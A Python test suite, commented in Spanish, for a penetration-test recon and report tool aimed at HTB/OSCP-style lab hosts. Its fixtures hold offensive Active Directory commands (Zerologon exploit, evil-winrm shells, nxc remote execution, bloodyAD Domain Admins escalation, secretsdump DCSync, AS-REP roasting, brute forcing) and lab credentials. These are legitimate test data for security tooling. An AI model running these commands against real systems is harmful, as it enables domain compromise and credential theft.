    assert not _is_ad_dns_artifact("sauna.egotistical-bank.local")
    assert not _is_ad_dns_artifact("egotistical-bank.local")   # dominio base: no es artefacto
    _doms_art = ["domaindnszones.egotistical-bank.local", "egotistical-bank.local",
                 "sauna.egotistical-bank.local"]   # 'domaindnszones' ordena ANTES que 'sauna'
    _html_art = build_html("10.0.0.1", [], {}, [], [], _doms_art, {}, [], None, "2026-01-01 00:00")
    assert "recon de <b>10.0.0.1 (sauna.egotistical-bank.local)</b>" in _html_art, \
        [l for l in _html_art.splitlines() if "recon de" in l]
    assert _html_art.count("domaindnszones.egotistical-bank.local") == 1   # solo en /etc/hosts, no en el título
    _md_art = build_markdown("10.0.0.1", [], {}, [], [], _doms_art, {}, [], None, "2026-01-01 00:00")
    assert _md_art.splitlines()[0] == "# palantir — recon de 10.0.0.1 (sauna.egotistical-bank.local)", \
        _md_art.splitlines()[0]
    assert "recon en curso" in md_pre_nf and "fuzzing en curso" not in md_pre_nf

    # Orden de severidad (crítica primero) y utilidades nuevas, sin tocar la red
    assert SEV_ORDER["critica"] < SEV_ORDER["alta"] < SEV_ORDER["media"] < SEV_ORDER["info"]

    # _finding_cred: extrae la credencial de un hallazgo (para agrupar), None si es general
    assert _finding_cred("AD (cred BR086): 2901 usuarios del dominio") == "BR086"
    assert _finding_cred("LDAP: credencial aportada válida — «AB920:weasal»") == "AB920"
    assert _finding_cred("SMB: Zerologon (CVE-2020-1472) — el DC es VULNERABLE") is None   # general
    assert _finding_cred("SMB (cred BR086): share(s) legible(s) — Shares, NETLOGON") == "BR086"
    assert _finding_cred("SMB (cred AB920): share(s) legible(s) — «Department Shares»") == "AB920"   # «» sin ':' no confunde

    # _findings_grouped: generales primero, luego cada credencial junta (orden de 1ª aparición),
    # dentro de cada grupo por severidad. Antes se intercalaban BR086 y AB920 (bug de UX reportado).
    _fg_in = [
        ("alta", "LDAP: credencial aportada válida — «BR086:Welcome1»"),
        ("info", "AD (cred BR086): política de contraseñas"),
        ("alta", "LDAP: credencial aportada válida — «AB920:weasal»"),
        ("critica", "SMB: Zerologon — el DC es VULNERABLE"),          # general, crítica
        ("alta", "AD (cred AB920): 'Domain Admins' — 1 miembro"),
        ("info", "SMB: autenticación nula aceptada"),                 # general, info
        ("alta", "AD (cred BR086): 'Domain Admins' — 1 miembro"),
    ]
    _fg = _findings_grouped(_fg_in)
    _fg_txt = [t for _s, t in _fg]
    # 1º los generales (Zerologon crítica antes que 'nula' info), 2º TODO BR086 junto, 3º TODO AB920
    assert _fg_txt[0].startswith("SMB: Zerologon") and _fg_txt[1].startswith("SMB: autenticación nula")
    _i_br = [i for i, t in enumerate(_fg_txt) if "BR086" in t]
    _i_ab = [i for i, t in enumerate(_fg_txt) if "AB920" in t]
    assert max(_i_br) < min(_i_ab), _fg_txt   # TODO BR086 antes que CUALQUIER AB920 (no intercalado)
    assert _fg_txt[_i_br[0]].startswith("LDAP")   # dentro de BR086, la 'alta' antes que la 'info'

    # _mssql_from_sql_browser: el SQL Browser (1434/udp) anuncia 'TCPPort: 1433' aunque 1433/tcp
    # no salga en el escaneo (túnel) → se añade MSSQL para probar credenciales. Formato real de nmap.
    _svc_brw = [{"port": 139, "proto": "tcp", "name": "netbios-ssn"},
                {"port": 1434, "proto": "udp", "name": "ms-sql-m", "product": "Microsoft SQL Server",
                 "version": "15.0.2000.5", "extrainfo": "ServerName: SQL01; TCPPort: 1433"}]
    _m = _mssql_from_sql_browser(_svc_brw)
    assert _m and _m["port"] == 1433 and _m["proto"] == "tcp" and classify(_m) == "mssql", _m
    # #0: el puerto sintético trae el esquema COMPLETO (state/tunnel) que produce parse_nmap_xml,
    # o is_web(p) peta con KeyError('tunnel') y render con KeyError('state') FUERA del try de
    # run_one → abortaba el objetivo entero sin report.html/findings.json (justo el host que esta
    # función existe para ayudar). is_web/version_str deben poder consumirlo sin lanzar.
    assert _m["state"] == "open" and _m["tunnel"] == "" and "banner" in _m and "scripts" in _m, _m
    assert set(_m) == {"port", "proto", "state", "name", "product", "version", "extrainfo", "tunnel", "banner", "scripts"}, set(_m)
    assert is_web(_m) is False and isinstance(version_str(_m), str)   # no KeyError
    # si 1433/tcp YA está entre los puertos vistos, no se duplica
    assert _mssql_from_sql_browser(_svc_brw + [{"port": 1433, "proto": "tcp", "name": "ms-sql-s"}]) is None
    # sin SQL Browser → nada
    assert _mssql_from_sql_browser([{"port": 139, "proto": "tcp", "name": "netbios-ssn"}]) is None

    shares_out = ("SMB 10.10.10.10 445 HOST Share     Permissions  Remark\n"
                  "SMB 10.10.10.10 445 HOST ADMIN$                 Remote Admin\n"
                  "SMB 10.10.10.10 445 HOST IPC$      READ         Remote IPC\n"
                  "SMB 10.10.10.10 445 HOST Users     READ\n"
                  "SMB 10.10.10.10 445 HOST Backups   READ,WRITE")
    assert _smb_readable_shares(shares_out) == ["Users", "Backups"]
    # BUG real: share con ESPACIO en el nombre ('Department Shares'). El formato de nxc es
    # '{name:<15} {perms:<22} {remark}' (confirmado en su código fuente), así que el nombre
    # puede llevar espacios y NO se trunca — partir por espacios daba 'Shares' y el spider
    # apuntaba a un share inexistente, perdiéndose el botín. Ahora se captura entero.
    _shares_sp = ("SMB 172.16.7.3 445 DC01 Share           Permissions     Remark\n"
                  "SMB 172.16.7.3 445 DC01 -----           -----------     ------\n"
                  "SMB 172.16.7.3 445 DC01 ADMIN$                          Remote Admin\n"
                  "SMB 172.16.7.3 445 DC01 Department Shares READ            \n"
                  "SMB 172.16.7.3 445 DC01 IPC$            READ            Remote IPC\n"
                  "SMB 172.16.7.3 445 DC01 NETLOGON        READ            Logon server share\n"
                  "SMB 172.16.7.3 445 DC01 SYSVOL          READ            Logon server share")
    assert _smb_readable_shares(_shares_sp) == ["Department Shares", "NETLOGON", "SYSVOL"], _smb_readable_shares(_shares_sp)
    # WDS/MDT/SCCM: shares de despliegue (guardan la cuenta de unión al dominio) — detección por nombre.
    assert _deploy_shares(["REMINST", "DeploymentShare$", "MDTBuildLab$", "SCCMContentLib$", "Users", "SYSVOL"]) == \
        ["REMINST", "DeploymentShare$", "MDTBuildLab$", "SCCMContentLib$"]   # solo los de despliegue, no los normales
    assert _deploy_shares(["Users", "NETLOGON", "Department Shares"]) == []   # ningún FP en shares corrientes
    spider_out = (
        "  id_rsa               A  1500  Tue Feb 25 13:03:22 2020\n"
        "  readme.md            A    10  Tue Feb 25 13:03:22 2020\n"
        "  contents             D     0  Mon Nov  8 14:43:45 2021\n"
        "\\contents\n"
        "  flag.txt             N    38  Mon Nov  8 14:43:45 2021\n"
        "  web.config           A    20  Mon Nov  8 14:43:45 2021\n"
        "\t\t4062912 blocks of size 1024. 414232 blocks available")
    loot = _interesting_files(spider_out)
    assert loot == ["id_rsa", "contents\\flag.txt", "contents\\web.config"], loot
    assert _ANSI_RE.sub("", "\x1b[92menum\x1b[0m\x1b[94m[*]\x1b[0m") == "enum[*]"
    qw = quick_wins([{"proto": "smb", "title": "SMB", "ports": [445], "steps": [],
                      "findings": [("alta", "share READ"), ("critica", "Pwn3d!")],
                      "next": ["cmd1", "cmd2"], "missing": []}])
    assert qw and qw[0]["sev"] == "critica" and qw[0]["cmds"][0] == "cmd1"
    # _cmds_for (vía quick_wins): el next-step con el MISMO CVE/nombre de ataque que el hallazgo
    # va PRIMERO, no el que resulte estar antes en res["next"] por orden de ejecución — bug real:
    # en un DC, fp_smb añade el next-step de RID cycling (sin relación) ANTES que el de explotar
    # Zerologon, así que el quick win de Zerologon enseñaba 'rpcclient: queryuser <RID>' como 1er
    # comando y el exploit de verdad (zerologon_tester.py) como 2º.
    qw_zero = quick_wins([{"proto": "smb", "title": "SMB / RPC", "ports": [445], "steps": [],
                           "findings": [("critica", "SMB: Zerologon (CVE-2020-1472) — el DC es "
                                        "VULNERABLE (comprobado, sin credenciales)")],
                           "next": ["rpcclient: 'queryuser <RID>' / brute de RIDs con seq+queryuser",
                                    "git clone https://github.com/SecuraBV/CVE-2020-1472 && "
                                    "python3 CVE-2020-1472/zerologon_tester.py NETBIOS-DEL-DC 10.0.0.1"],
                           "missing": []}])
    assert "CVE-2020-1472" in qw_zero[0]["cmds"][0]   # el exploit de Zerologon…
    assert len(qw_zero[0]["cmds"]) == 1                # …y SOLO ese: el RID cycling sin relación NO se cuela
    assert not any("queryuser" in c for c in qw_zero[0]["cmds"])
    # sin ningún next-step que casara, cae al orden original (hallazgo genérico, sin CVE/ataque fuerte)
    assert _cmds_for("Puerto 80 abierto", ["a", "b", "c", "d"]) == ["a", "b", "c"]

    # quick_wins() busca next-steps en TODO el protocolo (anon+default+provided), no solo en el
    # dict exacto del hallazgo — bug real visto en vivo: Pwn3d! por WinRM (Fase 5d, dict
    # 'reuse-winrm', sin next-steps propios) y 'evil-winrm -i ip -u X -p Y' (footprint anónimo,
    # dict 'winrm') — sin el agrupado, el quick win MÁS accionable del informe salía sin comando.
    _qwx_anon = {"proto": "winrm", "title": "WinRM", "ports": [5985], "steps": [],
                 "findings": [], "next": ["evil-winrm -i 10.0.0.1 -u X -p Y   # shell"], "missing": []}
    _qwx_reuse = {"proto": "reuse-winrm", "title": "Credenciales aportadas — WINRM", "ports": [5985],
                  "steps": [], "findings": [("critica", "WINRM: credencial aportada «X:Y» da acceso de ADMINISTRADOR (Pwn3d!)")],
                  "next": [], "missing": []}
    _qwx = quick_wins([_qwx_anon, _qwx_reuse])
    assert len(_qwx) == 1 and _qwx[0]["cmds"] == ["evil-winrm -i 10.0.0.1 -u X -p Y   # shell"], _qwx

    # F3 (operador real, tombwatcher): Pwn3d! por WINRM con una credencial reutilizada/descubierta
    # («john:1234») mientras el footprint anónimo del protocolo YA tenía un 'evil-winrm … -u henry
    # -p …' (la credencial APORTADA inicial, rellenada por _fill_cred_placeholder). Sin vincular SU
    # comando al hallazgo admin (_attach_cmd), quick_wins caía al pool y el quick win del admin
    # salía con «henry» — la credencial EQUIVOCADA. Ahora la rama pwn de provided/reuse/spray/
    # default-creds ata _cred_use_cmd(np, ip, u, p) al hallazgo, así que el quick win usa «john».
    _f3_pwn_f = "WINRM: credencial aportada «john:1234» da acceso de ADMINISTRADOR (Pwn3d!)"
    _f3_anon = {"proto": "winrm", "title": "WinRM", "ports": [5985], "steps": [], "findings": [],
                "next": ["evil-winrm -i 10.129.1.163 -u henry -p 'H3nry_987TGV!'   # shell cuando tengas credenciales válidas"],
                "missing": []}
    _f3_reuse = {"proto": "reuse-winrm", "title": "Credenciales aportadas — WINRM", "ports": [5985], "steps": [],
                 "findings": [("critica", _f3_pwn_f)], "next": [],
                 "_cmd_for": {_f3_pwn_f: [_cred_use_cmd("winrm", "10.129.1.163", "john", "1234")]}, "missing": []}
    _f3_admin = next(w for w in quick_wins([_f3_anon, _f3_reuse]) if "Pwn3d" in w["title"])
    assert _f3_admin["targeted"] is True, _f3_admin                       # comando vinculado, no injertado del pool
    assert all("-u john -p 1234" in c for c in _f3_admin["cmds"]), _f3_admin["cmds"]   # la credencial CORRECTA
    assert not any("henry" in c for c in _f3_admin["cmds"]), _f3_admin["cmds"]         # NUNCA la credencial aportada inicial
    # _cred_use_cmd con la credencial del propio hallazgo da el evil-winrm correcto (no un placeholder)
    assert _cred_use_cmd("winrm", "10.129.1.163", "john", "1234").startswith("evil-winrm -i 10.129.1.163 -u john -p 1234")

    # P7-B (operator-asked, HTB Active): una card "ya tienes Administrator (Pwn3d!)" NO debe sugerir
    # pasos PRE-FOOTHOLD de sesión nula (RID cycling 'queryuser <RID>', descargas 'smbclient -N')
    # que viven en el footprint SMB anónimo del MISMO protocolo — el quick win debe caer en el paso
    # credencial. (Antes salían el RID-brute y la descarga -N como 1ºs comandos del admin.)
    _p7_anon = {"proto": "smb", "title": "SMB / RPC", "ports": [445], "steps": [], "findings": [],
                "next": ["rpcclient: 'queryuser <RID>' / brute de RIDs con seq+queryuser",
                         "smbclient //10.129.110.163/Replication -N -c 'get \"x\\GPT.INI\" GPT.INI'   # descargar",
                         "nxc smb 10.129.110.163 -u Administrator -p Ticketmaster1968 -x whoami   # RCE si admin local"],
                "missing": []}
    _p7_reuse = {"proto": "reuse-smb", "title": "Credenciales aportadas — SMB", "ports": [445], "steps": [],
                 "findings": [("critica", "SMB: credencial aportada «Administrator:Ticketmaster1968» da acceso de ADMINISTRADOR (Pwn3d!)")],
                 "next": [], "missing": []}
    _p7_admin = next(w for w in quick_wins([_p7_anon, _p7_reuse]) if "Pwn3d" in w["title"])
    assert not any("queryuser <RID>" in c for c in _p7_admin["cmds"]), _p7_admin["cmds"]   # no RID-brute anónimo
    assert not any("smbclient" in c and " -N " in c for c in _p7_admin["cmds"]), _p7_admin["cmds"]   # no descarga -N anónima
    assert any("-u Administrator -p Ticketmaster1968" in c for c in _p7_admin["cmds"]), _p7_admin["cmds"]   # sí el paso credencial
    # _cmds_for puro: en un hallazgo POST-foothold filtra los pasos de sesión nula; en uno ANÓNIMO
    # (sesión nula) los mantiene (ahí el -N SÍ es el paso correcto).
    assert _cmds_for("SMB: credencial aportada «X» da acceso de ADMINISTRADOR (Pwn3d!)",
                     ["rpcclient: 'queryuser <RID>' / brute de RIDs", "nxc smb ip -u X -p Y -x whoami"]) == ["nxc smb ip -u X -p Y -x whoami"]
    assert _cmds_for("SMB: al menos un share legible (READ) vía sesión nula",
                     ["smbclient //ip/share -N -c ls", "b"]) == ["smbclient //ip/share -N -c ls", "b"]

    # El kerbrute inicial (lista PARCIAL, por wordlist, sin credenciales) queda suprimido de
    # Quick Wins cuando YA hay una enumeración de dominio completa (con credenciales) del MISMO
    # ad_users.txt — bug real: el operador veía "57 usuarios" y "2901 usuarios" como dos quick
    # wins separados, confuso, cuando el segundo ya incluye al primero por completo.
    _qwk_kerb = {"proto": "kerberos", "title": "Kerberos", "ports": [88], "steps": [],
                 "findings": [("alta", "Kerberos: 57 usuario(s) AD válidos por kerbrute (→ /tmp/ad_users.txt): aa, bb")],
                 "next": [], "missing": []}
    _qwk_full = {"proto": "reuse-smb", "title": "x", "ports": [445], "steps": [],
                 "findings": [("alta", "AD (cred X): 2901 usuarios del dominio (→ /tmp/ad_users.txt): Administrator, Guest")],
                 "next": [], "missing": []}
    _qwk_both = quick_wins([_qwk_kerb, _qwk_full])
    assert len(_qwk_both) == 1 and "2901 usuarios" in _qwk_both[0]["title"], _qwk_both   # el de 57 NO sale
    # sin la lista completa, el de kerbrute SÍ sale (es lo único que hay todavía)
    _qwk_only = quick_wins([_qwk_kerb])
    assert len(_qwk_only) == 1 and "57 usuario" in _qwk_only[0]["title"], _qwk_only

    # ── Asociación hallazgo→comando (bug #1 reportado en vivo por el operador) ──────────────────
    # Un hallazgo con su comando VINCULADO en origen (_attach_cmd → _cmd_for) muestra ESE comando
    # en quick_wins, NUNCA 'los primeros N del pool' (que encabezan los roasting AS-REP/Kerberoast
    # anónimos). Caso real: el ACL crítico «FullControl/WriteDACL sobre 'Domain Admins'» mostraba
    # GetNPUsers/GetUserSPNs en vez del 'bloodyAD add groupMember'. El fixture mete los roasting
    # ANTES en el pool a propósito: sin el fix, el win cae a ellos; con el fix, al bloodyAD.
    _acl_txt = ("AD (cred CT059): «CT059» tiene FullControl, WriteDACL sobre 'Domain Admins' → "
                "escalada DIRECTA a Domain Admins (meterse en el grupo)")
    _acl_fp = {"proto": "reuse-ldap", "title": "x", "ports": [389], "steps": [],
               "findings": [("critica", _acl_txt)],
               "next": ["impacket-GetNPUsers dom/U:P -request -dc-ip 1.2.3.4   # AS-REP roast",
                        "impacket-GetUserSPNs dom/U:P -request -dc-ip 1.2.3.4   # Kerberoast"],
               "missing": []}
    _attach_cmd(_acl_fp, _acl_txt,
                ["bloodyAD --host 1.2.3.4 -d dom -u CT059 -p '***' add groupMember 'Domain Admins' CT059   # te metes en el grupo"])
    _acl_qw = quick_wins([_acl_fp])
    assert _acl_qw and "bloodyAD" in _acl_qw[0]["cmds"][0], _acl_qw
    assert not any("GetNPUsers" in c or "GetUserSPNs" in c for c in _acl_qw[0]["cmds"]), _acl_qw
    # #35/#36: un hallazgo con comando vinculado en origen (_cmd_for) sale marcado 'targeted'; uno
    # genérico (primeros-N del pool) no. Invariante: todo win con _cmd_for es targeted.
    assert _acl_qw[0].get("targeted") is True, _acl_qw[0]
    _gen_qw = quick_wins([{"proto": "x", "title": "X", "ports": [1], "steps": [],
                           "findings": [("alta", "Puerto 80 abierto")], "next": ["nmap -sC", "a", "b"], "missing": []}])
    assert _gen_qw and _gen_qw[0].get("targeted") is False, _gen_qw
    # #36: regresión de la CLASE de bug de asociación hallazgo→comando. Tabla (una fila por tipo de
    # hallazgo crítico/alto de alto valor): con su comando vinculado en origen, el quick win debe (a)
    # mostrar ESE comando el primero y (b) salir marcado 'targeted' — nunca caer al re-escaneo
    # genérico que encabeza el pool. Añade una fila aquí al introducir una categoría crítica nueva.
    _assoc_cases = [
        # (texto del hallazgo, comando vinculado, subcadena del comando correcto, genérico prohibido)
        ("AD (cred U): «U» tiene WriteDACL sobre 'Domain Admins' → escalada DIRECTA",
         "bloodyAD --host 1.2.3.4 -d dom -u U -p P add groupMember 'Domain Admins' U", "bloodyAD", "GetNPUsers"),
        ("Web 80: .git/ expuesto (repositorio descargable → código fuente) — http://x/.git/HEAD",
         "git-dumper 'http://x/.git/' loot_git", "git-dumper", "--nuclei"),
        ("LDAP (cred alice): ¡DCSync permitido! hash de krbtgt recuperado",
         "impacket-secretsdump dom/alice:P@1.2.3.4   # DCSync", "secretsdump", "GetNPUsers"),
    ]
    for _ftxt, _fcmd, _want, _forbid in _assoc_cases:
        _afp = {"proto": "x", "title": "x", "ports": [1], "steps": [], "findings": [("critica", _ftxt)],
                "next": ["impacket-GetNPUsers dom/U:P -request   # AS-REP", "palantir x --nuclei   # nuclei"],
                "missing": []}
        _attach_cmd(_afp, _ftxt, [_fcmd])
        _aqw = quick_wins([_afp])
        assert _aqw and _want in _aqw[0]["cmds"][0], (_ftxt, _aqw)
        assert _aqw[0].get("targeted") is True, (_ftxt, _aqw[0])
        assert not any(_forbid in c for c in _aqw[0]["cmds"]), (_ftxt, _aqw[0]["cmds"])
    # _attach_cmd añade el comando a res['next'] si no estaba (sigue en la sección completa) y lo
    # guarda en la clave INTERNA '_cmd_for' (prefijo '_'), no en una clave pública.
    assert any("bloodyAD" in n for n in _acl_fp["next"]) and "_cmd_for" in _acl_fp
    # Defensa en profundidad: aunque NO haya _cmd_for, _STRONG_KW_RE ahora empareja por derecho de
    # ACL / grupo de alto valor (tokens distintivos presentes en hallazgo Y comando).
    assert _cmds_for("… GenericAll sobre 'Domain Admins' …",
                     ["impacket-GetNPUsers … # AS-REP",
                      "bloodyAD … add groupMember 'Domain Admins' CT059"]) \
        == ["bloodyAD … add groupMember 'Domain Admins' CT059"]
    # Bug real (reportado en vivo contra HTB Forest): el hallazgo SÍ casa un keyword fuerte
    # ("Domain Admins") pero NINGÚN next-step del pool lo menciona — p. ej. "AD grupo 'Domain
    # Admins': 1 miembro(s) — Administrator" (_rpc_enum_groups), que no tiene un paso propio.
    # Antes caía al fallback genérico "primeros N del pool" y colaba el GetNPUsers de OTRO
    # hallazgo del mismo footprint (el AS-REP roast de 'Usuarios por RPC null-session') como si
    # fuera el suyo. Mejor sin comando que uno engañoso.
    assert _cmds_for("AD grupo 'Domain Admins' (ADMINS DEL DOMINIO): 1 miembro(s) — administrator",
                     ["impacket-GetNPUsers dom/ -usersfile users.txt -no-pass -dc-ip 1.2.3.4   # AS-REP roast",
                      "nxc smb 1.2.3.4 --shares"]) == []
    # Dedup de quick_wins compara el comando SIN su comentario inline ('cmd   # nota'): el MISMO
    # comando emitido por dos footprints con comentarios distintos (GetNPUsers desde SMB y desde
    # LDAP) ya no sale DUPLICADO (bug #68).
    _d1 = {"proto": "smb", "title": "SMB", "ports": [445], "steps": [], "findings": [("critica", "F1")],
           "next": [], "missing": []}
    _attach_cmd(_d1, "F1", ["impacket-GetNPUsers dom/U:P -request -dc-ip 1.2.3.4   # AS-REP roast (con creds)"])
    _d2 = {"proto": "ldap", "title": "LDAP", "ports": [389], "steps": [], "findings": [("alta", "F2")],
           "next": [], "missing": []}
    _attach_cmd(_d2, "F2", ["impacket-GetNPUsers dom/U:P -request -dc-ip 1.2.3.4   # AS-REP roast (con credenciales válidas)"])
    _dup_cmds = [c for w in quick_wins([_d1, _d2]) for c in w["cmds"]]
    assert len(_dup_cmds) == 1, _dup_cmds
    # #6: un hallazgo web de alto valor (.git/.env/WebDAV/PUT) muestra su comando vinculado
    # (git-dumper/curl/davtest), no el re-escaneo genérico '--nuclei/--crawl' que encabeza el pool.
    _w6txt = "Web 80: .git/ expuesto (repositorio descargable → código fuente) — http://x/.git/HEAD"
    _w6 = {"proto": "web", "title": "Web", "ports": [80], "steps": [], "findings": [("alta", _w6txt)],
           "next": ["palantir x --nuclei --resume   # nuclei", "palantir x --crawl --resume   # crawl"], "missing": []}
    _attach_cmd(_w6, _w6txt, ["git-dumper 'http://x/.git/' loot_git_80   # descarga el repo .git expuesto"])
    _w6_qw = quick_wins([_w6])
    assert _w6_qw and "git-dumper" in _w6_qw[0]["cmds"][0], _w6_qw
    assert not any("--nuclei" in c or "--crawl" in c for c in _w6_qw[0]["cmds"]), _w6_qw
    # _tip_for: "qué hacer A MANO" por categoría de hallazgo — pedido explícito para uso en
    # OSCP (nada de explotación automatizada). Puro, por coincidencia de texto; cada win de
    # quick_wins() lleva su "tip" ya resuelto (None si ninguna categoría aplica).
    assert _tip_for("SMB: Zerologon (CVE-2020-1472) — el DC es VULNERABLE") is not None
    assert _tip_for("LDAP (cred alice): ¡DCSync permitido! hash de krbtgt recuperado (...)") is not None
    assert _tip_for("Puerto 80 abierto") is None   # texto sin ninguna categoría conocida → sin tip, no inventa nada
    assert all(w.get("tip") for w in qw), qw   # "Pwn3d!" y "share READ" SÍ tienen tip en este fixture
    assert not qw[0]["tip"].startswith("$") and "\n" not in qw[0]["tip"]   # prosa, nunca un comando a pegar

    # quick_wins: sin NINGÚN hallazgo crítico/alto (operator-asked: "si no hay vector claro de
    # entrada que recomiende fuerza bruta") se promueve la sugerencia de brutespray (si existe)
    # como fallback — antes la caja de Quick Wins se quedaba vacía y ni se imprimía, dejando al
    # operador sin "por dónde empezar" pese a tener una sugerencia razonable más abajo.
    _bs_fp_qw = {"proto": "brutespray", "title": "Fuerza bruta multi-protocolo (brutespray)",
                 "ports": [], "steps": [],
                 "findings": [("info", "2 servicio(s) crackeable(s) por diccionario (ftp, smbnt)")],
                 "next": ["brutespray -H ftp://x:21 -H smbnt://x:445 -u users.txt -p rockyou.txt"],
                 "missing": []}
    _novec_qw = quick_wins([{"proto": "web", "title": "Web", "ports": [80], "steps": [],
                             "findings": [("media", "Web 80: falta X-Frame-Options")],
                             "next": [], "missing": []}, _bs_fp_qw])
    assert len(_novec_qw) == 1 and _novec_qw[0]["sev"] == "info"
    assert "brutespray" in _novec_qw[0]["cmds"][0], _novec_qw
    assert "Sin hallazgo crítico/alto" in _novec_qw[0]["title"]
    # Con un hallazgo crítico/alto YA presente, no hace falta el fallback — brutespray se queda
    # fuera de Quick Wins (sigue en el informe completo, solo no aquí).
    _conhit_qw = quick_wins([{"proto": "smb", "title": "SMB", "ports": [445], "steps": [],
                              "findings": [("alta", "SMB: algo crítico")],
                              "next": ["cmd1"], "missing": []}, _bs_fp_qw])
    assert not any(w["sev"] == "info" for w in _conhit_qw), _conhit_qw
    # Sin brutespray en los footprints (0 o 1 servicio crackeable: nunca se construyó esa
    # sugerencia), el fallback no inventa nada — la caja se queda vacía, igual que antes.
    assert quick_wins([{"proto": "web", "title": "Web", "ports": [80], "steps": [],
                        "findings": [("media", "Web 80: falta X-Frame-Options")],
                        "next": [], "missing": []}]) == []
    # _known_web_product: banner genérico de nmap, el título SÍ delata el producto
    web_svc = [{"port": 5000, "proto": "tcp", "name": "http",
                "product": "Microsoft HTTPAPI httpd", "version": "2.0",
                "scripts": {"http-title": "FortiLogger | Log and Report System"}}]
    kw = _known_web_product(web_svc)
    assert kw == (5000, "FortiLogger", KNOWN_VULN_WEB_PRODUCTS[0][2])
    assert _known_web_product([{"port": 80, "proto": "tcp", "name": "http",
                                "product": "Apache", "version": "",
                                "scripts": {"http-title": "Welcome"}}]) is None
    # #3: whatweb detecta el producto aunque el título/banner de nmap no lo delate.
    _ww_svc = [{"port": 5000, "proto": "tcp", "name": "http", "product": "Microsoft HTTPAPI httpd",
                "version": "2.0", "scripts": {"http-title": "Loading..."}}]
    assert _known_web_product(_ww_svc) is None   # sin whatweb: el título genérico no casa
    assert _known_web_product(_ww_svc, {5000: "FortiLogger[1.0]"}) == (5000, "FortiLogger", KNOWN_VULN_WEB_PRODUCTS[0][2])
    qw_known = quick_wins([], [{"ports": [5000], "service": "http", "product": "FortiLogger",
                                "version": "", "term": "FortiLogger", "exploits": [],
                                "known": True, "known_note": "RCE sin autenticación"}])
    assert qw_known and qw_known[0]["sev"] == "critica" and "FortiLogger" in qw_known[0]["title"]
    assert qw_known[0].get("tip") is None   # producto conocido sin categoría propia: no inventa un tip genérico
    # _detect_win_build + rebaja de exploits de SO antiguo contra un host moderno
    win10_svc = [{"port": 3389, "scripts": {"rdp-ntlm-info": "Product_Version: 10.0.17763"}}]
    assert _detect_win_build(win10_svc) == 17763
    srv2019_svc = [{"port": 445, "scripts": {"smb-os-discovery": "OS: Windows Server 2019 Standard 17763"}}]
    assert _detect_win_build(srv2019_svc) == 17763   # no confunde el "2019" del nombre con el build real
    assert _detect_win_build([{"port": 80, "scripts": {}}]) is None
    # #64: smb-os-discovery es un HOST script (va en `host`, no en los scripts por-puerto): un DC
    # SIN RDP cuyo SO solo delata smb-os-discovery debe detectar el build desde `host`. Antes se
    # leía solo de los scripts por-puerto → None → la rebaja de exploits de SO antiguo no se
    # aplicaba y ~30 exploits RPC/DCOM ancestrales salían como accionables contra un DC moderno.
    _dc_no_rdp = [{"port": 445, "scripts": {}}, {"port": 389, "scripts": {}}]
    _dc_host = {"smb-os-discovery": "OS: Windows Server 2019 Standard 17763; FQDN: dc01.corp.local"}
    assert _detect_win_build(_dc_no_rdp, _dc_host) == 17763, "build desde el HOST script"
    assert _detect_win_build(_dc_no_rdp) is None   # sin host no hay forma (regresión del bug)
    old_exploits = [{"title": "Microsoft Windows XP/2000 - 'RPC DCOM' Remote (MS03-026)",
                     "edb": "66", "path": "/x", "platform": "windows", "type": "remote", "sev": "alta"},
                    {"title": "Vendor X - Modern RCE 2026", "edb": "99", "path": "/y",
                     "platform": "windows", "type": "remote", "sev": "alta"}]
    assert _OLD_OS_TITLE_RX.search(old_exploits[0]["title"])
    assert not _OLD_OS_TITLE_RX.search(old_exploits[1]["title"])
    md = build_markdown("10.10.10.10", ports, host, fprs, vlns, ["inlanefreight.htb"],
                        web_fix, vhost_fix, None, "2026-01-01 00:00")
    for needle in ("# palantir", "Quick wins", "share READ", "## SMB", "EDB-17491", "/admin", "| Puerto |"):
        assert needle in md, f"falta '{needle}' en el Markdown"
    assert "💡" in md and "NETLOGON" in md   # "share READ" trae su tip también en el Markdown
    assert "## WHOIS" in md and "## WHOIS ()" not in md   # ports=[] no debe dejar un '()' colgando
    assert "registrador: Foo" in md

    # _group_footprints_by_protocol + render agrupado: footprint anónimo + credenciales por
    # defecto + credenciales aportadas del MISMO protocolo van en UN solo grupo (antes 2-3
    # secciones separadas — el caso real que lo motivó: "Credenciales aportadas" mezclaba
    # TODOS los protocolos en un único bloque, sin distinguir SMB de LDAP). "msrpc" (footprint
    # anónimo, classify()) y "wmi" (como lo prueba nxc, _NXC_PROTO_OF) son el MISMO servicio
    # con nombres distintos — deben normalizarse al mismo grupo, no quedar partidos en dos.
    _grp_fprs = [
        {"proto": "msrpc", "title": "MSRPC / WMI", "ports": [135],
         "steps": [], "findings": [("info", "MSRPC expuesto")], "next": [], "missing": []},
        {"proto": "creds-wmi", "title": "Credenciales por defecto — WMI", "ports": [135],
         "steps": [{"cmd": "nxc wmi x -u Administrator -p ''", "ok": False,
                    "output": "STATUS_LOGON_FAILURE", "note": "n"}],
         "findings": [], "next": [], "missing": []},
        {"proto": "reuse-wmi", "title": "Credenciales aportadas — WMI", "ports": [135],
         "steps": [{"cmd": "nxc wmi x -u alice -p ***", "ok": True, "output": "[+] x\\alice:***", "note": "n"}],
         "findings": [("alta", "WMI: credencial aportada válida — «alice:***»")], "next": [], "missing": []},
    ]
    assert len(_group_footprints_by_protocol(_grp_fprs)) == 1   # msrpc+creds-wmi+reuse-wmi: UN grupo
    # web multi-puerto: dos footprints 'web' (80 y 50000) son servicios DISTINTOS → DOS grupos, no
    # uno (antes el 2º puerto pisaba al 1º en groups["web"]["anon"] y el informe perdía todos los
    # puertos web menos el último — bug real HTB Jeeves 80+50000: solo salía el 50000).
    _web_fprs = [
        {"proto": "web", "title": "Web http://:80", "ports": [80],
         "steps": [], "findings": [("info", "Web 80: IIS")], "next": [], "missing": []},
        {"proto": "web", "title": "Web http://:50000", "ports": [50000],
         "steps": [], "findings": [("info", "Web 50000: Jetty")], "next": [], "missing": []},
    ]
    _web_groups = _group_footprints_by_protocol(_web_fprs)
    assert len(_web_groups) == 2, _web_groups
    assert {g["title"] for g in _web_groups} == {"Web http://:80", "Web http://:50000"}, _web_groups
    assert sorted(p for g in _web_groups for p in g["ports"]) == [80, 50000], _web_groups
    _webmd = build_markdown("10.0.0.9", [], {}, _web_fprs, [], [], {}, [], None, "2026-01-01 00:00")
    assert "Web http://:80" in _webmd and "Web http://:50000" in _webmd, _webmd   # LAS DOS, no solo el último
    _gdoc = build_html("10.0.0.5", [], {}, _grp_fprs, [], [], {}, [], None, "2026-01-01 00:00")
    assert _gdoc.count('id="sec-fp-') == 1               # un solo <details> de protocolo, no 3
